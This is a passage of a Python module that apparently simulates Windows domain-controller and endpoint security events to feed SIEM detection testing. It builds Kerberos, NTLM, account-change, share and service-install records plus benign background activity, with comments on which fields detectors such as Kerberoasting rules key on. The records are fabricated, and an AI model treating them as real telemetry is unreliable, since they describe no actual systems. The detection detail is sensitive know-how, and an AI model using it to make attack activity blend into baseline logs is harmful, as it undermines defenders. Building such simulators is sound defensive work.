        "Attributes":             _ca_request_attributes(
            config, user_info, template_name=template_name,
            san_value=san_override, san_kind=san_kind),
        "Disposition":            "2",
        "Subject":                subj,
        "SubjectAlternativeName": _ca_san_text(san_override, san_kind),
        "CertificateTemplate":    template_name,
        "RequestOSVersion":       _CA_REQUEST_OS_VERSION,
        "RequestCSPProvider":     _CA_REQUEST_CSP,
        "RequestClientInfo":      _ca_request_client_info(requester,
                                                          _ca_request_host(config, user_info),
                                                          client_process),
        "AuthenticationService":  "NTLM",
        "AuthenticationLevel":    "Privacy",
        "DCOMorRPC":              "DCOM",
    }
    return _build_event(4888, ca_host, event_data, success=False, ts=ts)


def _dc_logon_event(user_info, config, *, logon_type=3, auth_pkg=_KRB_PACKAGE,
                    ip_override=None, logon_id=None, ts=None) -> dict:
    """Emit a 4624 on the DC matching the Kerberos/NTLM auth that just succeeded.

    Real DCs log their own 4624 (type 3) whenever they process a successful
    authentication.  SIEM correlation rules join this DC-side 4624 to the
    endpoint-side 4624 via timestamp proximity and matching TargetUserName.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "-"
    logon_id = logon_id or _new_logon_id()
    dc_short = _get_dc_short(config)
    event_data = {
        "SubjectUserSid":            _SID_SYSTEM,
        "SubjectUserName":           dc_short + "$",
        "SubjectDomainName":         domain,
        "SubjectLogonId":            "0x3e7",
        "TargetUserSid":             _stable_user_sid(user_info["username"]),
        "TargetUserName":            user_info["username"],
        "TargetDomainName":          domain,
        "TargetLogonId":             logon_id,
        "LogonType":                 str(logon_type),
        "LogonProcessName":          "Kerberos" if auth_pkg == _KRB_PACKAGE else "NtLmSsp ",
        "AuthenticationPackageName": auth_pkg,
        "WorkstationName":           "-" if auth_pkg == _KRB_PACKAGE else dc_short,
        "LogonGuid":                 _new_logon_guid(),
        "TransmittedServices":       "-",
        "LmPackageName":             "-",
        "KeyLength":                 "0",
        "ProcessId":                 _LSASS_PID_HEX,
        "ProcessName":               "C:\\Windows\\System32\\lsass.exe",
        "IpAddress":                 ip if ip and ip != "-" else "-",
        "IpPort":                    str(random.randint(49152, 65535)),
        "ImpersonationLevel":        "%%1833",
        "RestrictedAdminMode":       "-",
        "TargetOutboundUserName":    "-",
        "TargetOutboundDomainName":  "-",
        "VirtualAccount":            "%%1843",
        "TargetLinkedLogonId":       "0x0",
        "ElevatedToken":             "%%1843",
    }
    return _build_event(4624, dc_host, event_data, success=True, ts=ts)


def _build_4768(user_info, config, *, ip_override=None, encryption=None,
                status="0x0", cert_issuer="", cert_serial="", cert_thumbprint="",
                preauth_type="2", preauth_encryption="N/A", ticket_options="0x40810010",
                ts=None) -> dict:
    """4768 – Kerberos TGT request (DC event, success=Status 0x0).

    `preauth_type` is the Windows numeric pre-authentication type. The default
    "2" is PA-ENC-TIMESTAMP (password). Smart-card/PKINIT logons are recorded as
    "15" (PA-PK-AS-REP_OLD) in the documented 4768 sample, with "16"
    (PA-PK-AS-REQ) and "17" (PA-PK-AS-REP) as the other PKINIT codes; callers
    using any of them must also populate cert_issuer/cert_serial/cert_thumbprint
    and `preauth_encryption` (the pre-authentication flow's etype, e.g. "0x12").
    """
    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "-"
    enc = encryption or random.choice(_TICKET_ENC_NORMAL)
    success = (status == "0x0")
    dns_domain_upper = _get_dns_domain(config).upper()
    svc_name = "krbtgt" if success else f"krbtgt/{dns_domain_upper}"
    enc_desc = {"0x12": "AES256-CTS-HMAC-SHA1-96", "0x11": "AES128-CTS-HMAC-SHA1-96",
                "0x17": "RC4-HMAC", "0x3": "DES-CBC-MD5"}.get(enc, enc)
    dc_supported = "0x1F (DES, RC4, AES128-SHA96, AES256-SHA96)"
    client_enc_types = ("\n\t\tAES256-CTS-HMAC-SHA1-96\n\t\tAES128-CTS-HMAC-SHA1-96"
                        "\n\t\tRC4-HMAC-NT\n\t\tRC4-HMAC-NT-EXP\n\t\tRC4-HMAC-OLD-EXP")
    event_data = {
        "TargetUserName":                   user_info["username"],
        "TargetDomainName":                 dns_domain_upper,
        "TargetSid":                        _stable_user_sid(user_info["username"]) if success else _SID_ANON,
        "ServiceName":                      svc_name,
        "ServiceSid":                       f"{_SYNTH_DOMAIN_SID}-502" if success else _SID_ANON,
        "TicketOptions":                    ticket_options,
        "Status":                           status,
        "TicketEncryptionType":             enc,
        "PreAuthType":                      preauth_type,
        "IpAddress":                        _win_ip(ip),
        "IpPort":                           str(random.randint(49152, 65535)) if ip and ip != "-" else "0",
        "CertIssuerName":                   cert_issuer,
        "CertSerialNumber":                 cert_serial,
        "CertThumbprint":                   cert_thumbprint,
        "ResponseTicket":                   "N/A",
        "AccountSupportedEncryptionTypes":  "N/A",
        "AccountAvailableKeys":             "N/A",
        "ServiceSupportedEncryptionTypes":  dc_supported,
        "ServiceAvailableKeys":             "AES-SHA1, RC4",
        "DCSupportedEncryptionTypes":       dc_supported,
        "DCAvailableKeys":                  "AES-SHA1, RC4",
        "ClientAdvertizedEncryptionTypes":  client_enc_types,
        "SessionKeyEncryptionType":         enc,
        "PreAuthEncryptionType":            preauth_encryption,
    }
    return _build_event(4768, dc_host, event_data, success=success, ts=ts,
)


def _build_4769(user_info, config, *, service_spn=None, encryption=None,
                status="0x0", ip_override=None, ts=None) -> dict:
    """4769 – Kerberos service-ticket request (DC event)."""
    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "-"
    spn = service_spn or random.choice(_SERVICE_ACCOUNT_SPNS)
    enc = encryption or random.choice(_TICKET_ENC_NORMAL)
    success = (status == "0x0")
    svc_acct = _SPN_TO_SERVICE_ACCOUNT.get(spn)
    if svc_acct:
        svc_name = svc_acct
    elif spn.lower().startswith("krbtgt"):
        svc_name = "krbtgt"
    elif "/" in spn:
        svc_name = spn.split("/")[1].split(":")[0].split(".")[0].upper() + "$"
    else:
        svc_name = spn
    # Post-Jan-2025 CU (event Version 2) adds ticket-hash and per-principal encryption-capability
    # fields. We model the SERVICE as AES-capable (msds-SET includes AES), so an RC4 (0x17) service
    # ticket against it is a DOWNGRADE — the modern Kerberoasting signal the newer detectors use
    # (weak ticket enc vs. AES-capable account), independent of the legacy "0x17 only" heuristic.
    svc_supported = "0x1F (DES, RC4, AES128-SHA96, AES256-SHA96)"
    client_adv = ("\n\t\tAES256-CTS-HMAC-SHA1-96\n\t\tAES128-CTS-HMAC-SHA1-96"
                  "\n\t\tRC4-HMAC-NT\n\t\tRC4-HMAC-NT-EXP\n\t\tRC4-HMAC-OLD-EXP")
    event_data = {
        "TargetUserName":        f"{user_info['username']}@{_get_dns_domain(config).upper()}",
        "TargetDomainName":      _get_dns_domain(config).upper(),
        "ServiceName":           svc_name,
        "ServiceSid":            _stable_user_sid(spn) if success else _SID_ANON,
        "TicketOptions":         "0x40810000",
        "TicketEncryptionType":  enc if success else "0xFFFFFFFF",
        "IpAddress":             _win_ip(ip),
        "IpPort":                str(random.randint(49152, 65535)) if ip and ip != "-" else "0",
        "Status":                status,
        "LogonGuid":             _new_logon_guid(),
        "TransmittedServices":   "-",
        # --- Version 2 (Jan 2025 CU) fields ---
        "RequestTicketHash":     _ticket_hash() if success else "N/A",
        "ResponseTicketHash":    _ticket_hash() if success else "N/A",
        "AccountSupportedEncryptionTypes": "N/A",
        "AccountAvailableKeys":  "N/A",
        "ServiceSupportedEncryptionTypes": svc_supported if success else "N/A",
        "ServiceAvailableKeys":  "AES-SHA1, RC4" if success else "N/A",
        "DCSupportedEncryptionTypes": "0x1F (DES, RC4, AES128-SHA96, AES256-SHA96)",
        "DCAvailableKeys":       "AES-SHA1, RC4",
        "ClientAdvertizedEncryptionTypes": client_adv,
        # modern DCs issue an AES session key even when the service ticket itself is RC4
        "SessionKeyEncryptionType": "0x12" if success else "0xFFFFFFFF",
    }
    return _build_event(4769, dc_host, event_data, success=success, ts=ts,
)


def _build_4771(user_info, config, *, status="0x18", ip_override=None, ts=None) -> dict:
    """4771 – Kerberos pre-authentication failed (DC event, failure only)."""
    dc_host = _get_dc_hostname(config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "-"
    event_data = {
        "TargetUserName":        user_info["username"],
        "TargetSid":             _stable_user_sid(user_info["username"]),
        "ServiceName":           f"krbtgt/{_get_dns_domain(config).upper()}",
        "TicketOptions":         "0x40810010",
        "Status":                status,
        "PreAuthType":           "2",
        "IpAddress":             _win_ip(ip),
        "IpPort":                str(random.randint(49152, 65535)),
        "CertIssuerName":        "",
        "CertSerialNumber":      "",
        "CertThumbprint":        "",
    }
    with _STATE_LOCK:
        _FAIL_COUNTS[user_info["username"]] = _FAIL_COUNTS.get(user_info["username"], 0) + 1
    return _build_event(4771, dc_host, event_data, success=False, ts=ts,
)


def _build_4776(user_info, config, *, status="0x0", workstation=None, ts=None) -> dict:
    """4776 – NTLM credential validation (DC event)."""
    dc_host = _get_dc_hostname(config)
    ws = (workstation or user_info.get("hostname") or "UNKNOWN").split(".")[0].upper()
    success = (status == "0x0")
    event_data = {
        "PackageName":     _NTLM_PACKAGE,
        "TargetUserName":  user_info["username"],
        "Workstation":     ws,
        "Status":          status,
    }
    return _build_event(4776, dc_host, event_data, success=success, ts=ts,
)


# UAC value constants for 4720/4722/4738
# WARNING: these are LDAP userAccountControl values. Event 4738's OldUacValue/NewUacValue
# fields are SAM USER_ACCOUNT flags ([MS-SAMR]), a DIFFERENT bitmask — there
# USER_NORMAL_ACCOUNT is 0x10 and USER_DONT_EXPIRE_PASSWORD is 0x200. Passing the LDAP
# constants into a 4738 emits a change that contradicts the %%-token beside it, which
# defeats the intended detector. Use SAM literals
# for 4738; these constants are correct for LDAP-facing events such as 4720.
_UAC_NORMAL_ACCOUNT        = "0x200"     # 512: normal user account (LDAP)
_UAC_ACCOUNTDISABLE        = "0x202"     # 514: disabled + normal
_UAC_DONT_EXPIRE_PASSWD    = "0x10200"   # 66048: normal + DONT_EXPIRE_PASSWORD
_UAC_PASSWD_NOTREQD        = "0x220"     # 544: PASSWD_NOTREQD + normal

_DEFAULT_LOCAL_ACCOUNTS = ["Administrator", "Guest", "DefaultAccount", "WDAGUtilityAccount"]


def _build_4720(user_info, config, *, target_username, target_sid,
                sam_account_name=None, display_name="-", upn="-",
                new_uac_value=_UAC_ACCOUNTDISABLE, logon_id=None,
                ts=None) -> dict:
    """4720 – A user account was created (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":      target_username,
        "TargetDomainName":    domain,
        "TargetSid":           target_sid,
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   domain,
        "SubjectLogonId":      logon_id or _new_logon_id(),
        "PrivilegeList":       "-",
        "SamAccountName":      sam_account_name or target_username,
        "DisplayName":         display_name,
        "UserPrincipalName":   upn,
        "HomeDirectory":       "-",
        "HomePath":            "-",
        "ScriptPath":          "-",
        "ProfilePath":         "-",
        "UserWorkstations":    "-",
        "PasswordLastSet":     _iso_ts(ts),
        "AccountExpires":      "%%1794",
        "PrimaryGroupId":      "513",
        "AllowedToDelegateTo": "-",
        "OldUacValue":         "0x0",
        "NewUacValue":         new_uac_value,
        "UserAccountControl":  "%%2080\r\n\t\t%%2082" if new_uac_value == _UAC_ACCOUNTDISABLE else "%%2080",
        "UserParameters":      "-",
        "SidHistory":          "-",
        "LogonHours":          "%%1793",
    }
    return _build_event(4720, dc_host, event_data, success=True, ts=ts)


def _build_4722(user_info, config, *, target_username, target_sid,
                logon_id=None, ts=None) -> dict:
    """4722 – A user account was enabled (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":    target_username,
        "TargetDomainName":  domain,
        "TargetSid":         target_sid,
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
    }
    return _build_event(4722, dc_host, event_data, success=True, ts=ts)


def _build_4725(user_info, config, *, target_username, target_sid,
                logon_id=None, ts=None) -> dict:
    """4725 – A user account was disabled (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":    target_username,
        "TargetDomainName":  domain,
        "TargetSid":         target_sid,
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
    }
    return _build_event(4725, dc_host, event_data, success=True, ts=ts)


def _build_4724(user_info, config, *, target_username, target_sid,
                logon_id=None, ts=None) -> dict:
    """4724 – An attempt was made to reset an account's password (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":    target_username,
        "TargetDomainName":  domain,
        "TargetSid":         target_sid,
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
    }
    return _build_event(4724, dc_host, event_data, success=True, ts=ts)


def _build_4726(user_info, config, *, target_username, target_sid,
                logon_id=None, ts=None) -> dict:
    """4726 – A user account was deleted (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":    target_username,
        "TargetDomainName":  domain,
        "TargetSid":         target_sid,
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "PrivilegeList":     "-",
    }
    return _build_event(4726, dc_host, event_data, success=True, ts=ts)


def _build_4738(user_info, config, *, target_username, target_sid,
                sam_account_name=None, old_uac_value=_UAC_NORMAL_ACCOUNT,
                new_uac_value=_UAC_NORMAL_ACCOUNT, uac_control="-",
                allowed_to_delegate="-", sid_history="-",
                logon_id=None, ts=None) -> dict:
    """4738 – A user account was changed (DC event)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "Dummy":               "-",
        "TargetUserName":      target_username,
        "TargetDomainName":    domain,
        "TargetSid":           target_sid,
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   domain,
        "SubjectLogonId":      logon_id or _new_logon_id(),
        "PrivilegeList":       "-",
        "SamAccountName":      sam_account_name or target_username,
        "DisplayName":         "-",
        "UserPrincipalName":   "-",
        "HomeDirectory":       "-",
        "HomePath":            "-",
        "ScriptPath":          "-",
        "ProfilePath":         "-",
        "UserWorkstations":    "-",
        "PasswordLastSet":     "-",
        "AccountExpires":      "-",
        "PrimaryGroupId":      "-",
        "AllowedToDelegateTo": allowed_to_delegate,
        "OldUacValue":         old_uac_value,
        "NewUacValue":         new_uac_value,
        "UserAccountControl":  uac_control,
        "UserParameters":      "-",
        "SidHistory":          sid_history,
        "LogonHours":          "-",
    }
    return _build_event(4738, dc_host, event_data, success=True, ts=ts)


# Benign event generators

def _benign_interactive_logon(config, session_context):
    """User logs on interactively at their workstation (LogonType 2).
    Produces: DC 4768 + DC 4624 + endpoint 4624 + optional 4672.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    _publish_logon(u)   # session start -> cloud sign-in + network traffic for this user correlate

    t0 = time.time()
    logon_id = _new_logon_id()
    is_admin = random.random() < 0.15
    result = []
    result.append(json.dumps(_build_4768(u, config, ts=t0 - random.uniform(2.0, 4.0))))
    result.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t0 - random.uniform(0.8, 1.5))))
    result.append(json.dumps(_build_4624(u, config, logon_type=2, auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id, elevated=is_admin, ts=t0)))
    if is_admin:
        result.append(json.dumps(_build_4672(u, config, logon_id=logon_id, ts=t0 + 0.05)))
    return result


def _benign_network_share_logon(config, session_context):
    """User's workstation accesses a file share (LogonType 3, Kerberos).
    Produces: DC 4769 TGS + DC 4624 + server-side 4624.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    server_spns = [s for s in _SERVICE_ACCOUNT_SPNS if s.startswith("cifs/")]
    spn = random.choice(server_spns or _SERVICE_ACCOUNT_SPNS)
    server_fqdn = spn.split("/")[1].split(":")[0]
    if "." not in server_fqdn:
        server_fqdn = f"{server_fqdn}.{_get_dns_domain(config)}"

    t0 = time.time()
    logon_id = _new_logon_id()
    result = []
    result.append(json.dumps(_build_4769(u, config, service_spn=spn, ts=t0 - random.uniform(2.0, 3.5))))
    result.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t0 - random.uniform(0.8, 1.5))))
    result.append(json.dumps(_build_4624(u, config, logon_type=3, auth_pkg=_KRB_PACKAGE,
                                         workstation_override=server_fqdn,
                                         target_logon_id=logon_id, ts=t0)))
    # Server-side share audit for the same logon session: 5140 once per share
    # connection, and a 5145 for the file opened when Detailed File Share is audited.
    share, path, files = random.choice(_server_shares(server_fqdn))
    t1 = t0 + random.uniform(0.02, 0.2)
    result.append(json.dumps(_build_5140(u, config, computer=server_fqdn, share_name=share,
                                         share_path=path, logon_id=logon_id, ts=t1)))
    if random.random() < 0.35:
        result.append(json.dumps(_build_5145(
            u, config, computer=server_fqdn, share_name=share, share_path=path,
            relative_target=random.choice(files), logon_id=logon_id,
            ts=t1 + random.uniform(0.05, 2.0))))
    return result


# Shares per file server (UNC share name, local path, typical relative targets).
_FILE_SERVER_SHARES = {
    "fs": [
        (r"\\*\Shared",      r"\??\D:\Shares\Shared",
         [r"Finance\Q3 Forecast.xlsx", r"HR\Benefits 2026.pdf", r"Projects\Roadmap.pptx",
          r"Templates\Letterhead.dotx", r"IT\Install\README.txt"]),
        (r"\\*\Departments", r"\??\D:\Shares\Departments",
         [r"Sales\Pipeline.xlsx", r"Marketing\Brand Guide.pdf", r"Legal\NDA Template.docx"]),
        (r"\\*\Home$",       r"\??\D:\Home",
         [r"Documents\notes.txt", r"Desktop\todo.docx", "desktop.ini"]),
    ],
    "backup": [
        (r"\\*\Backups",     r"\??\E:\Backups",
         [r"Daily\catalog.xml", r"Weekly\manifest.json"]),
    ],
}


def _server_shares(server_fqdn):
    short = server_fqdn.split(".")[0].lower()
    return _FILE_SERVER_SHARES["backup" if short.startswith("backup") else "fs"]


# Software that registers its own scheduled tasks / services as part of routine
# install and self-update. (task name, command, arguments, trigger)
_BENIGN_SCHED_TASKS = [
    (r"\GoogleSystem\GoogleUpdater\GoogleUpdaterTaskSystem{ver}",
     r"C:\Program Files (x86)\Google\GoogleUpdater\{ver}\updater.exe", "--wake --system", "daily"),
    (r"\MicrosoftEdgeUpdateTaskMachineCore{{{guid}}}",
     r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", "/c", "logon"),
    (r"\MicrosoftEdgeUpdateTaskMachineUA{{{guid}}}",
     r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", "/ua /installsource scheduler", "daily"),
    (r"\Adobe Acrobat Update Task",
     r"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\AdobeARM.exe", "", "logon"),
    (r"\Mozilla\Firefox Default Browser Agent {hex}",
     r"C:\Program Files\Mozilla Firefox\default-browser-agent.exe", "do-task \"{hex}\"", "daily"),
    (r"\Microsoft\Office\Office Automatic Updates 2.0",
     r"C:\Program Files\Common Files\Microsoft Shared\ClickToRun\OfficeC2RClient.exe",
     "/frequentupdate SCHEDULEDTASK displaylevel=False", "daily"),
]

_BENIGN_SERVICES = [
    ("GoogleUpdaterService{ver}", r'"C:\Program Files (x86)\Google\GoogleUpdater\{ver}\updater.exe" --system --windows-service', 2),
    ("edgeupdate",  r'"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc', 2),
    ("edgeupdatem", r'"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /medsvc', 3),
    ("MozillaMaintenance", r'"C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"', 3),
    ("ZoomCptService", r'"C:\Program Files\Common Files\Zoom\Support\CptService.exe" -user_path "C:\Users\Public"', 3),
    ("AdobeARMservice", r'"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\armsvc.exe"', 2),
]


_UPDATER_VERSIONS = ["128.0.6537.0", "129.0.6668.0", "130.0.6723.0"]


def _software_tokens(host):
    """The token set of one host's installs, so a task/service name and its binary path
    agree. The Edge task GUID and the Firefox install hash are fixed per machine in
    reality -- drawn per call they made every re-registration a new, never-seen task
    name. The updater version steps forward every two weeks, staggered per host."""
    h = int(hashlib.sha256(f"sw:{host.lower()}".encode()).hexdigest(), 16)
    fortnight = int(time.time() // (14 * 86400))
    tok = {"{ver}": _UPDATER_VERSIONS[(h + fortnight) % len(_UPDATER_VERSIONS)],
           "{guid}": str(uuid.UUID(int=h >> 128)).upper(),
           "{hex}": f"{h & ((1 << 64) - 1):016X}"}

    def fill(s):
        for k, v in tok.items():
            s = s.replace(k, v)
        return s
    return fill


def _benign_scheduled_task_create(config, session_context):
    """Software updater registers its scheduled task (4698, Subject = SYSTEM machine
    account during an elevated installer run)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    name, cmd, args, trig = random.choice(_BENIGN_SCHED_TASKS)
    fill = _software_tokens(u["hostname"])
    machine = {**u, "username": u["hostname"].split(".")[0].upper() + "$"}
    return json.dumps(_build_4698(machine, config, task_name=fill(name), command=fill(cmd),
                                  arguments=fill(args),
                                  author=f"{_get_domain(config)}\\{u['username']}",
                                  trigger=trig, logon_id="0x3e7"))


def _benign_service_install(config, session_context):
    """Software installer registers a Windows service (4697 Security + 7045 System)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    name, image, start = random.choice(_BENIGN_SERVICES)
    fill = _software_tokens(u["hostname"])
    name, image = fill(name), fill(image)
    t = time.time()
    return [json.dumps(_build_4697(config, computer=u["hostname"], service_name=name,
                                   service_file=image, start_type=start, ts=t)),
            json.dumps(_build_7045(config, computer=u["hostname"], service_name=name,
                                   image_path=image, start_type=start, ts=t + 0.01))]


def _benign_workstation_unlock(config, session_context):
    """User unlocks their screen (LogonType 7)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    _publish_logon(u)
    return json.dumps(_build_4624(u, config, logon_type=7, auth_pkg=_NEG_PACKAGE))


def _benign_logoff(config, session_context):
    """Close an existing open session with a 4634 or 4647.
    This is the only generator that mutates _OPEN_SESSIONS.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    # Find an open session for the user's hostname — only emit logoff if
    # one exists AND it has been open long enough (5+ minutes) to be realistic.
    session = _pop_open_session(u["hostname"], u["username"])
    if not session:
        # No open session for this user — fall back to any other open session
        # on the same host (matches real behaviour: system-initiated logoffs).
        session = _pop_open_session(u["hostname"])
    if not session:
        # Nothing open → skip; logoff without matching logon is forbidden.
        return None

    age = time.time() - session["start"]
    if age < 300:  # < 5 min
        # Put the session back; it's too fresh to be logged off realistically.
        with _STATE_LOCK:
            _OPEN_SESSIONS.setdefault(u["hostname"], []).append(session)
        return None

    # Interactive logons → 4647 (user-initiated) + a trailing 4634
    # Non-interactive → just 4634
    if session["logon_type"] in (2, 10, 11):
        t0 = time.time()
        e1 = _build_4647(session, config, ts=t0)
        e2 = _build_4634(session, config, ts=t0 + 0.2)
        return [json.dumps(e1), json.dumps(e2)]
    else:
        return json.dumps(_build_4634(session, config))


def _benign_service_logon(config, session_context):
    """A service account logon (LogonType 5) — always gets 4672 privileges."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    svc_name = random.choice(_SERVICE_ACCOUNT_SAMS)
    fake_user = {**u, "username": svc_name}
    logon_id = _new_logon_id()
    t = time.time()
    logon = _build_4624(fake_user, config, logon_type=5, auth_pkg=_NEG_PACKAGE,
                        target_logon_id=logon_id, ts=t)
    priv = _build_4672(fake_user, config, logon_id=logon_id, is_service=True,
                       ts=t + 0.01)
    return [json.dumps(logon), json.dumps(priv)]


def _benign_dc_self_logon(config, session_context):
    """DC self-authentication — the background noise DCs constantly generate.

    Produces a mix of:
      - Type 5 service logon (svchost.exe starting a service as SYSTEM/machine acct)
      - Type 7 unlock (admin unlocking DC console)
      - Self-TGT request (DC's machine account requesting its own krbtgt)
    """
    dc_host = _get_dc_hostname(config)
    dc_short = _get_dc_short(config)
    domain = _get_domain(config)
    dc_machine_acct = dc_short + "$"
    dc_user = {
        "username": dc_machine_acct,
        "hostname": dc_host,
        "ip": "127.0.0.1",
    }
    events = []
    t = time.time()

    scenario = random.choices(
        ["service", "unlock", "tgt"],
        weights=[50, 20, 30], k=1)[0]

    if scenario == "service":
        svc = random.choice(_SERVICE_ACCOUNT_SAMS + [dc_machine_acct, "SYSTEM"])
        svc_user = {**dc_user, "username": svc}
        events.append(json.dumps(
            _build_4624(svc_user, config, logon_type=5,
                        auth_pkg=_NEG_PACKAGE,
                        workstation_override=dc_host,
                        ip_override="-", ts=t)))
    elif scenario == "unlock":
        admin_user = {**dc_user, "username": "Administrator"}
        events.append(json.dumps(
            _build_4624(admin_user, config, logon_type=7,
                        auth_pkg=_NEG_PACKAGE,
                        workstation_override=dc_host,
                        ip_override="127.0.0.1", ts=t)))
    else:
        events.append(json.dumps(
            _build_4768(dc_user, config,
                        ip_override="::1", ts=t)))

    return events


def _benign_scheduled_task_logon(config, session_context):
    """Scheduled task fires (LogonType 4 – Batch)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    return json.dumps(_build_4624(u, config, logon_type=4, auth_pkg=_NEG_PACKAGE))


def _benign_cached_logon(config, session_context):
    """Laptop offline, uses cached creds (LogonType 11)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    _publish_logon(u)
    return json.dumps(_build_4624(u, config, logon_type=11, auth_pkg=_NEG_PACKAGE))


def _benign_rdp_logon(config, session_context):
    """Benign RDP into user's machine from another internal host (LogonType 10).
    Produces: DC 4769 TGS + DC 4624 + endpoint 4624 + optional 4672.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    if _focus_user():
        return None     # Bad User: the session comes from another host, not the target's computer
    _publish_logon(u)
    src = _pick_windows_user(session_context)
    src_ip = src["ip"] if src and src["ip"] != u["ip"] else "10.10.10.200"

    t0 = time.time()
    logon_id = _new_logon_id()
    is_admin = random.random() < 0.3
    result = []
    result.append(json.dumps(_build_4769(u, config, service_spn=f"TERMSRV/{u['hostname']}", ts=t0 - random.uniform(2.0, 3.5))))
    result.append(json.dumps(_dc_logon_event(u, config, ip_override=src_ip,
                                             logon_id=logon_id, ts=t0 - random.uniform(0.8, 1.5))))
    result.append(json.dumps(_build_4624(u, config, logon_type=10, auth_pkg=_KRB_PACKAGE,
                                         ip_override=src_ip, target_logon_id=logon_id,
                                         elevated=is_admin, ts=t0)))
    if is_admin:
        result.append(json.dumps(_build_4672(u, config, logon_id=logon_id, ts=t0 + 0.05)))
    return result


def _benign_sql_access(config, session_context):
    """User connects to SQL Server — 4769 TGS for MSSQLSvc SPN with AES."""
    u = _pick_windows_user_corr(session_context)
    if not u:
        return None
    sql_spns = [s for s in _SERVICE_ACCOUNT_SPNS if s.startswith("MSSQLSvc/")]
    spn = random.choice(sql_spns)
    return json.dumps(_build_4769(u, config, service_spn=spn, encryption="0x12"))


def _benign_web_app_access(config, session_context):
    """User accesses intranet web app — 4769 TGS for HTTP SPN with AES."""
    u = _pick_windows_user_corr(session_context)
    if not u:
        return None
    http_spns = [s for s in _SERVICE_ACCOUNT_SPNS if s.startswith("HTTP/")]
    spn = random.choice(http_spns)
    return json.dumps(_build_4769(u, config, service_spn=spn, encryption="0x12"))


def _benign_ldap_query(config, session_context):
    """Workstation queries AD — 4769 TGS for LDAP SPN with AES."""
    u = _pick_windows_user_corr(session_context)
    if not u:
        return None
    ldap_spns = [s for s in _SERVICE_ACCOUNT_SPNS if s.startswith("LDAP/")]
    spn = random.choice(ldap_spns)
    return json.dumps(_build_4769(u, config, service_spn=spn, encryption="0x12"))


def _benign_dc_ldap_search(config, session_context):
    """1644 baseline: the ordinary expensive LDAP searches a DC logs all day.

    With Field Engineering diagnostics on, a DC writes 1644 for every search over the
    expensive/inefficient thresholds (the lab DC wrote ~2k a day). Most come from users'
    and services' lookups against the domain root, the schema poll, and the SCCM site
    server reading its own System Management publication. That last row is the normal
    accessor of the container, so a user enumerating it (sccm_container_recon) stands
    out against a WEC baseline instead of being the only 1644 the DC ever sent.
    """
    base_dn = _domain_dn(config)
    dns = _get_dns_domain(config)
    roll = random.random()
    if roll < 0.08:                      # SCCM site server reads its site publication
        who = {"username": "SCCM01$", "ip": _sccm_site_server_ip(config)}
        return json.dumps(_build_1644(
            who, config, search_base=f"CN=System Management,CN=System,{base_dn}",
            ldap_filter="(objectClass=mSSMSManagementPoint)", scope="onelevel",
            attributes="mSSMSMPName,mSSMSSiteCode,dNSHostName,mSSMSCapabilities",
            visited=random.randint(4, 9), returned=random.randint(2, 4),
            used_indexes="idx_objectClass:9:N;"))
    if roll < 0.20:                      # schema/config poll by a managed service account
        who = {"username": "gMSA_sync$", "ip": _sccm_site_server_ip(config)}
        return json.dumps(_build_1644(
            who, config, search_base=f"CN=Schema,CN=Configuration,{base_dn}",
            ldap_filter="(objectClass=*)", scope="onelevel",
            attributes="objectClass,lDAPDisplayName,attributeID",
            visited=random.randint(1400, 1900), returned=random.randint(1400, 1900),
            used_indexes="PDNT_index:1700:N;"))
    u = _pick_windows_user(session_context)
    if not u:
        return None
